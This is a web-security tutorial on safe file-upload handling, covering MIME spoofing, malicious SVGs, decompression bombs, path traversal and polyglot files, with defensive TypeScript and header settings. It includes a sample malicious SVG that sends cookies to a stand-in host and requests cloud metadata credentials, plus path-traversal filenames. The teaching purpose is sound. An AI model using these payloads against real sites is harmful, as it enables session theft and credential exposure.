---
title: "Handling untrusted uploads: MIME spoofing, polyglots and SVG traps"
date: 2026-12-31
summary: Why file extensions and Content-Type headers cannot be trusted, how SVGs hide Stored XSS and SSRF, how decompression bombs crash workers, and how cookieless domains and content-addressed storage protect integrity.
series: web-security
order: 402
part: Backend, data and edge
draft: false
---

**What you'll learn:** why accepting user files is far more dangerous than validating JSON, how to defend against MIME spoofing, malicious SVGs, image decompression bombs, and polyglot files, how to build a safe upload pipeline with magic-byte checks and content-addressed storage, and why serving uploads from a cookieless domain matters as much as validating them.

File uploads cross one of the highest-risk trust boundaries in any SaaS application. Whether users upload a workspace logo, a project avatar, or a PDF invoice attachment, they are handing you raw untrusted binary bytes that two complex parsers will soon process: your backend media library and another user's web browser.

## Five upload attacks to plan for

Following the OWASP File Upload Cheat Sheet, design your upload pipeline around five concrete attack classes:

| Attack | How it works | Primary defence |
| --- | --- | --- |
| **MIME & extension spoofing** | Attacker renames `evil.html` to `logo.png` and sends `Content-Type: image/png` | Ignore filename and header; inspect the file's **magic bytes** (binary signature) |
| **Malicious SVG (XSS & SSRF)** | **Scalable Vector Graphics (SVG)** is XML — it can embed `<script>`, `onload="..."`, or external `<image href="http://169.254.169.254/...">` | Reject SVG unless strictly required; otherwise sanitize with an allowlist and never render inline on your app origin |
| **Decompression bomb (OOM)** | A 50 KB compressed PNG declares dimensions of 50,000 × 50,000 px and expands to ~10 GB in RAM, crashing your worker with **Out of Memory (OOM)** | Enforce max upload bytes at the reverse proxy *and* strict pixel limits before full decode |
| **Path traversal** | Filename `../../etc/passwd` tricks code that joins user filenames onto a filesystem path | Never use user filenames as storage keys; store by **SHA-256** content hash or UUID |
| **Polyglot & MIME sniffing** | A file is simultaneously valid GIF and valid HTML (`GIF89a<html><script>...`), executing if the browser sniffs it on your main origin | Re-encode raster images, serve from a cookieless domain, and send `X-Content-Type-Options: nosniff` |

### Why SVG is a special trap

Unlike PNG or JPEG, SVG is an **Extensible Markup Language (XML)** document that supports JavaScript execution and external network references:

```xml
<!-- Malicious SVG: Stored XSS in browsers AND SSRF in server-side renderers -->
<svg xmlns="http://www.w3.org/2000/svg" onload="fetch('https://evil.example/steal?c='+document.cookie)">
  <image href="http://169.254.169.254/latest/meta-data/iam/security-credentials/" width="100" height="100" />
</svg>
```

If you serve that file from `https://app.example.com/uploads/logo.svg` with `Content-Type: image/svg+xml`, opening the URL directly executes **Cross-Site Scripting (XSS)** inside your app's origin (see [XSS from first principles](/blog/xss-from-first-principles)). Worse, if a backend worker converts that SVG to PNG using an unhardened renderer, the `<image href="...">` element can trigger **Server-Side Request Forgery (SSRF)** against your cloud metadata endpoint (see [Preventing SSRF](/blog/preventing-ssrf)).

## Building a safe upload pipeline (bad vs fixed)

Never trust `file.mimetype` (derived from the client's `Content-Type` header) or `file.originalname`. Both are attacker-controlled strings.

```ts
// BAD: trusts client MIME header, uses user filename, and decodes unbounded pixels
app.post('/api/projects/:id/avatar', upload.single('file'), async (req, res) => {
  if (req.file.mimetype !== 'image/png') return res.status(400).end();
  // Path traversal if originalname is "../../.env"
  await fs.writeFile(`./uploads/${req.file.originalname}`, req.file.buffer);
  // Decompression bomb: a 50 KB PNG can allocate gigabytes of RAM here
  const thumb = await sharp(req.file.buffer).resize(256, 256).toBuffer();
  res.json({ ok: true, size: thumb.length });
});
```

Instead, validate at four distinct layers: proxy size limit, magic-byte inspection, bounded re-encoding, and content-addressed write-once object storage (**Amazon S3**, **Cloudflare R2**, or **Google Cloud Storage (GCS)**):

```ts
import crypto from 'node:crypto';
import { fileTypeFromBuffer } from 'file-type';
import sharp from 'sharp';

const ALLOWED_MIMES = new Set(['image/png', 'image/jpeg', 'image/webp']);
const MAX_UPLOAD_BYTES = 5 * 1024 * 1024;   // 5 MB compressed
const MAX_INPUT_PIXELS = 25_000_000;        // 5000 x 5000 px ceiling

export async function processAvatarUpload(rawBuffer: Buffer) {
  if (rawBuffer.byteLength === 0 || rawBuffer.byteLength > MAX_UPLOAD_BYTES) {
    throw new Error('File size out of bounds');
  }

  // 1. Inspect magic bytes (e.g. PNG: 89 50 4E 47 0D 0A 1A 0A), never the filename
  const detected = await fileTypeFromBuffer(rawBuffer);
  if (!detected || !ALLOWED_MIMES.has(detected.mime)) {
    throw new Error('Unsupported or spoofed file type');
  }

  // 2. Enforce pixel ceiling BEFORE full decode, then re-encode to strip EXIF & polyglot bytes
  const cleanPng = await sharp(rawBuffer, { limitInputPixels: MAX_INPUT_PIXELS })
    .rotate() // normalize orientation before stripping metadata
    .resize(1024, 1024, { fit: 'inside', withoutEnlargement: true })
    .png({ compressionLevel: 9 })
    .toBuffer();

  // 3. Content-addressed key via Secure Hash Algorithm 256-bit (SHA-256)
  const sha256 = crypto.createHash('sha256').update(cleanPng).digest('hex');
  const storageKey = `avatars/${sha256}.png`;

  // Write to S3/R2/GCS with immutable key (never user-supplied filename)
  await objectStore.putObject({
    key: storageKey,
    body: cleanPng,
    contentType: 'image/png',
    ifNoneMatch: '*', // write-once semantics: never overwrite existing hash
  });

  return { storageKey, sha256, bytes: cleanPng.byteLength };
}
```

Re-encoding raster images through `sharp` (with `limitInputPixels`) accomplishes three security goals at once: it rejects decompression bombs before allocating gigabytes of memory, strips GPS/camera EXIF metadata that could leak user privacy, and destroys any hidden HTML or script payload appended inside a polyglot file.

## Serving uploads safely: cookieless domains and headers

Validating on upload is only half the job; serving the file safely is the other half. If you serve user-uploaded files from `https://app.example.com/files/...`, any browser parsing bug or accidental SVG/HTML upload runs on the **exact same origin** as your application and can access authenticated APIs (see [Cookies, tokens and BFF](/blog/cookies-tokens-and-bff)).

Lock down the serving layer with three controls:

1. **Host uploads on a separate cookieless domain:** Serve user files from a completely different registrable domain — for example, `https://usercontent.example-cdn.net`, not `uploads.example.com` (because cookies scoped to `Domain=.example.com` would still be sent to subdomains).
2. **Enforce strict response headers on every object:**
   ```http
   Content-Type: image/png
   X-Content-Type-Options: nosniff
   Content-Disposition: attachment; filename="invoice-2026-04.pdf"
   Content-Security-Policy: default-src 'none'; sandbox
   ```
   - `X-Content-Type-Options: nosniff` stops browsers from guessing HTML/JS when the declared type is an image or binary.
   - `Content-Disposition: attachment` forces downloads (such as PDFs or CSVs) to save to disk instead of rendering inline.
   - `Content-Security-Policy: default-src 'none'; sandbox` puts inline previews into an opaque sandboxed origin where scripts cannot execute even if an HTML or SVG file slips through.
3. **Verify integrity on read or via background scrubbing:** Storing the SHA-256 digest in PostgreSQL alongside the object key lets you detect silent storage corruption or unauthorized tampering, failing loudly (`500`) instead of serving altered bytes.

## Operational trade-offs

- **API-buffered uploads vs presigned direct-to-S3/R2/GCS uploads:** Buffering 5 MB avatars through your API is simple and gives immediate synchronous validation. For large files (50 MB+ videos or archives), buffering exhausts API memory and worker threads. Instead, issue a short-lived **presigned URL** (with `content-length-range` conditions) into a private **quarantine bucket**, run magic-byte checks, re-encoding, and optional antivirus scanning (such as ClamAV) asynchronously in an isolated worker, and only promote verified objects to the public serving bucket.
- **Accepting SVG vs raster-only:** If your product does not genuinely need vector logos, disallow SVG entirely and accept only PNG, JPEG, and WebP. If you must accept SVG, parse and sanitize it with a strict XML allowlist (stripping `<script>`, `<foreignObject>`, all `on*` event attributes, and external `href` references) and always serve it from the cookieless domain with `sandbox` **Content Security Policy (CSP)**.

## CI verification

Add automated upload security tests in CI that send hostile fixtures through your real HTTP upload endpoint:

- Upload an HTML file renamed to `avatar.png` with `Content-Type: image/png` and assert a `400` or `415` rejection.
- Upload an SVG containing `<script>` and `onload=` and assert it is either rejected or stripped clean.
- Upload a tiny crafted PNG whose header declares `50000 × 50000` pixels and assert the worker rejects it cleanly without spiking memory.
- Upload a file named `../../evil.png` and assert the resulting storage key is a SHA-256 hex digest containing no path separators.
- Fetch a stored file and assert the HTTP response includes `X-Content-Type-Options: nosniff` and the expected `Content-Disposition` and `Content-Security-Policy` headers.

> [!PRINCIPLE] Core principle
> Treat every uploaded file as hostile binary input. Validate magic bytes instead of filenames or headers, enforce pixel and byte limits before decoding, re-encode raster images into content-addressed write-once storage, and serve user files from a cookieless domain with `nosniff` and sandboxed CSP headers.
